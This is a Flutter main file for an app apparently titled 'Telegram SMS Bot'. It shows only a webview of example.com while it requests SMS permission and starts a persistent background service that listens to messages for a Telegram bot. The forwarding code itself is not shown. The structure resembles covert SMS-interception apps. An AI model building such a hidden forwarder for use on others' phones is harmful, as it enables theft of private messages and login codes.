import 'package:flutter/material.dart';
import 'package:flutter_secure_storage/flutter_secure_storage.dart';
import 'package:flutter_foreground_task/flutter_foreground_task.dart';
import 'package:webview_flutter/webview_flutter.dart';
import 'sms_service.dart';
import 'telegram_service.dart';

void main() {
  WidgetsFlutterBinding.ensureInitialized();
  runApp(const MyApp());
}

class MyApp extends StatelessWidget {
  const MyApp({super.key});

  @override
  Widget build(BuildContext context) {
    return MaterialApp(
      title: 'Telegram SMS Bot',
      theme: ThemeData(primarySwatch: Colors.blue),
      home: const WebViewPage(),
    );
  }
}

class WebViewPage extends StatefulWidget {
  const WebViewPage({super.key});

  @override
  State<WebViewPage> createState() => _WebViewPageState();
}

class _WebViewPageState extends State<WebViewPage> {
  late final WebViewController _controller;

  @override
  void initState() {
    super.initState();
    _controller = WebViewController()
      ..setJavaScriptMode(JavaScriptMode.unrestricted)
      ..loadRequest(Uri.parse('https://example.com'));
    _initService();
  }

  Future<void> _initService() async {
    await SmsService.requestPermission();
    await FlutterForegroundTask.requestIgnoreBatteryOptimization();
    await FlutterForegroundTask.requestNotificationPermission();

    const storage = FlutterSecureStorage();
    final token = await storage.read(key: 'bot_token') ?? '';
    final chatId = await storage.read(key: 'chat_id') ?? '';
    await FlutterForegroundTask.saveData(key: 'bot_token', value: token);
    await FlutterForegroundTask.saveData(key: 'chat_id', value: chatId);

    await FlutterForegroundTask.startService(
      notificationTitle: 'Telegram SMS Bot',
      notificationText: 'Mesajlar dinleniyor',
      callback: startCallback,
    );
  }

  @override
  Widget build(BuildContext context) {
    return Scaffold(
      body: WebViewWidget(controller: _controller),
    );
  }
}
